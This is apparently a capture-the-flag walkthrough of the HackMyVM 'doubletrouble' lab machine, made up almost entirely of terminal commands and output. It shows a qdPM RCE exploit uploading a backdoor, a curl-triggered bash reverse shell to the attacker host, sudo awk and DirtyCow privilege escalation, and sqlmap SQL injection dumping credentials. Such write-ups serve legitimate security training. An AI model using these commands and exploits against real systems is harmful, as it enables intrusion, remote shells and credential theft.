---
date: 2025-02-03T16:39:11+08:00
title : 'HackMyVM-doubletrouble'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sVC -O 192.168.1.59 -p 22,80 -o nmapscan/nmap_tcp
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey:
|   2048 6a:fe:d6:17:23:cb:90:79:2b:b1:2d:37:53:97:46:58 (RSA)
|   256 5b:c4:68:d1:89:59:d7:48:b0:96:f3:11:87:1c:08:ac (ECDSA)
|_  256 61:39:66:88:1d:8f:f1:d0:40:61:1e:99:c5:1a:1f:f4 (ED25519)
80/tcp open  http    Apache httpd 2.4.38 ((Debian))
|_http-title: qdPM | Login
|_http-server-header: Apache/2.4.38 (Debian)
MAC Address: 08:00:27:48:32:AB (PCS Systemtechnik/Oracle VirtualBox virtual NIC)


$ gobuster dir -u http://192.168.1.59/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x html,php,txt,zip
/images               (Status: 301) [Size: 313] [--> http://192.168.1.59/images/]
/.html                (Status: 403) [Size: 277]
/.php                 (Status: 403) [Size: 277]
/uploads              (Status: 301) [Size: 314] [--> http://192.168.1.59/uploads/]
/index.php            (Status: 200) [Size: 5810]
/css                  (Status: 301) [Size: 310] [--> http://192.168.1.59/css/]
/template             (Status: 301) [Size: 315] [--> http://192.168.1.59/template/]
/core                 (Status: 301) [Size: 311] [--> http://192.168.1.59/core/]
/install              (Status: 301) [Size: 314] [--> http://192.168.1.59/install/]
/js                   (Status: 301) [Size: 309] [--> http://192.168.1.59/js/]
/check.php            (Status: 200) [Size: 0]
/sf                   (Status: 301) [Size: 309] [--> http://192.168.1.59/sf/]
/readme.txt           (Status: 200) [Size: 470]
/robots.txt           (Status: 200) [Size: 26]
/secret               (Status: 301) [Size: 313] [--> http://192.168.1.59/secret/]
/backups              (Status: 301) [Size: 314] [--> http://192.168.1.59/backups/]
/batch                (Status: 301) [Size: 312] [--> http://192.168.1.59/batch/]
/.html                (Status: 403) [Size: 277]
/.php                 (Status: 403) [Size: 277]
/server-status        (Status: 403) [Size: 277]

$ searchsploit qdPM 9.1
------------------------------------------------------------------ ---------------------------------
 Exploit Title                                                    |  Path
------------------------------------------------------------------ ---------------------------------
qdPM 9.1 - 'cfg[app_app_name]' Persistent Cross-Site Scripting    | php/webapps/48486.txt
qdPM 9.1 - 'filter_by' SQL Injection                              | php/webapps/45767.txt
qdPM 9.1 - 'search[keywords]' Cross-Site Scripting                | php/webapps/46399.txt
qdPM 9.1 - 'search_by_extrafields[]' SQL Injection                | php/webapps/46387.txt
qdPM 9.1 - 'type' Cross-Site Scripting                            | php/webapps/46398.txt
qdPM 9.1 - Arbitrary File Upload                                  | php/webapps/48460.txt
qdPM 9.1 - Remote Code Execution                                  | php/webapps/47954.py
qdPM 9.1 - Remote Code Execution (Authenticated)                  | php/webapps/50175.py
qdPM 9.1 - Remote Code Execution (RCE) (Authenticated) (v2)       | php/webapps/50944.py
qdPM < 9.1 - Remote Code Execution                                | multiple/webapps/48146.py
------------------------------------------------------------------ ---------------------------------
Shellcodes: No Results

$ searchsploit -m 50944
  Exploit: qdPM 9.1 - Remote Code Execution (RCE) (Authenticated) (v2)
      URL: https://www.exploit-db.com/exploits/50944
     Path: /usr/share/exploitdb/exploits/php/webapps/50944.py
    Codes: CVE-2020-7246
 Verified: True
File Type: Python script, Unicode text, UTF-8 text executable
Copied to: /home/dingtom/50944.py

$ steghide info doubletrouble.jpg
"doubletrouble.jpg":
  format: jpeg
  capacity: 4.7 KB
Try to get information about embedded data ? (y/n) y
Enter passphrase:
steghide: could not extract any data with that passphrase!

$ stegcracker doubletrouble.jpg /usr/share/wordlists/rockyou.txt
Counting lines in wordlist..
Attacking file 'doubletrouble.jpg' with wordlist '/usr/share/wordlists/rockyou.txt'..
Successfully cracked file with password: 92camaros
Tried 134404 passwords
Your file has been written to: doubletrouble.jpg.out
92camaro

$ steghide info doubletrouble.jpg
"doubletrouble.jpg":
  format: jpeg
  capacity: 4.7 KB
Try to get information about embedded data ? (y/n) y
Enter passphrase: 92camaro
  embedded file "creds.txt":
    size: 30.0 Byte
    encrypted: rijndael-128, cbc
    compressed: yes

$ steghide extract -sf doubletrouble.jpg
Enter passphrase: 92camaro
wrote extracted data to "creds.txt".

$ cat creds.txt
otisrush@localhost.com
otis666

$ python3 50944.py -url http://192.168.1.59/  -u otisrush@localhost.com -p otis666
You are not able to use the designated admin account because they do not have a myAccount page.

The DateStamp is 2025-02-03 07:19
Backdoor uploaded at - > http://192.168.1.59/uploads/users/125333-backdoor.php?cmd=whoami

$ curl 'http://192.168.1.59/uploads/users/125333-backdoor.php?cmd=bash%20-c%20%22bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F192.168.1.32%2F1234%200%3E%261%22'

$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.1.32] from (UNKNOWN) [192.168.1.59] 34816
bash: cannot set terminal process group (507): Inappropriate ioctl for device
bash: no job control in this shell
www-data@doubletrouble:/var/www/html/uploads/users$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

www-data@doubletrouble:/var/www/html/uploads/users$ sudo -l
Matching Defaults entries for www-data on doubletrouble:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User www-data may run the following commands on doubletrouble:
    (ALL : ALL) NOPASSWD: /usr/bin/awk

www-data@doubletrouble:/var/www/html/uploads/users$ sudo awk 'BEGIN {system("/bin/sh")}'
# id
uid=0(root) gid=0(root) groups=0(root)

root@doubletrouble:~# passwd
New password: 123
Retype new password: 123
passwd: password updated successfully

root@doubletrouble:~# scp doubletrouble.ova dingtom@192.168.1.32:/home/dingtom
```

再次导入进去，机器名称为 inner

```text
$ nmap -sVC -O 192.168.1.60 -p 22,80 -o nmapscan/nmap_tcp
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 6.0p1 Debian 4+deb7u4 (protocol 2.0)
| ssh-hostkey:
|   1024 e8:4f:84:fc:7a:20:37:8b:2b:f3:14:a9:54:9e:b7:0f (DSA)
|   2048 0c:10:50:f5:a2:d8:74:f1:94:c5:60:d7:1a:78:a4:e6 (RSA)
|_  256 05:03:95:76:0c:7f:ac:db:b2:99:13:7e:9c:26:ca:d1 (ECDSA)
80/tcp open  http    Apache httpd 2.2.22 ((Debian))
|_http-server-header: Apache/2.2.22 (Debian)
|_http-title: Site doesn't have a title (text/html).
MAC Address: 08:00:27:2A:55:9E (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 3.X
OS CPE: cpe:/o:linux:linux_kernel:3
OS details: Linux 3.2 - 3.16
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

放到本地跑 sqlmap

```text
$ cat http_pak
POST /index.php HTTP/1.1
Host: 192.168.1.60
Content-Length: 28
Cache-Control: max-age=0
Accept-Language: zh-CN,zh;q=0.9
Origin: http://192.168.1.60
Content-Type: application/x-www-form-urlencoded
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.6778.140 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://192.168.1.60/
Accept-Encoding: gzip, deflate, br
Connection: keep-alive

uname=1&psw=1&btnLogin=Login

$ sqlmap -r http_pak --batch --dbs
...
Parameter: uname (POST)
    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: uname=1' AND (SELECT 5022 FROM (SELECT(SLEEP(5)))lqgi) AND 'mZBk'='mZBk&psw=1&btnLogin=Login
...
available databases [2]:
[*] doubletrouble
[*] information_schema

$ sqlmap -r http_pak -D doubletrouble --tables
...
Database: doubletrouble
[1 table]
+-------+
| users |
+-------+

$ sqlmap -r http_pak --batch -D doubletrouble -T users --columns
...
Database: doubletrouble
Table: users
[2 columns]
+----------+--------------+
| Column   | Type         |
+----------+--------------+
| password | varchar(255) |
| username | varchar(255) |
+----------+--------------+

$ sqlmap -r http_pak --batch -D doubletrouble -T users -C 'username,password' --dump
Database: doubletrouble
Table: users
[2 entries]
+----------+----------+
| username | password |
+----------+----------+
| montreux | GfsZxc1  |
| clapton  | ZubZub99 |
+----------+----------+

$ ssh clapton@192.168.1.60
clapton@192.168.1.60's password:ZubZub99
clapton@doubletrouble:~$ id
uid=1000(clapton) gid=1000(clapton) groups=1000(clapton)

clapton@doubletrouble:~$ cat user.txt
6CEA7A737C7C651F6DA7669109B5FB52

clapton@doubletrouble:~$ uname -a
Linux doubletrouble 3.2.0-4-amd64 #1 SMP Debian 3.2.78-1 x86_64 GNU/Linux
```

版本很低，直接 dirtycow 内核提权

```text
$ searchsploit -m 40847
clapton@doubletrouble:~$ g++ -Wall -pedantic -O2 -std=c++11 -pthread -o dcow 40847.cpp -lutil
clapton@doubletrouble:~$ ./dcow -s
Running ...
Password overridden to: dirtyCowFun

Received su prompt (Password: )

root@doubletrouble:~# echo 0 > /proc/sys/vm/dirty_writeback_centisecs
root@doubletrouble:~# cp /tmp/.ssh_bak /etc/passwd
root@doubletrouble:~# rm /tmp/.ssh_bak
root@doubletrouble:~# id
uid=0(root) gid=0(root) groups=0(root)

root@doubletrouble:~# cat root.txt
1B8EEA89EA92CECB931E3CC25AA8DE21
```
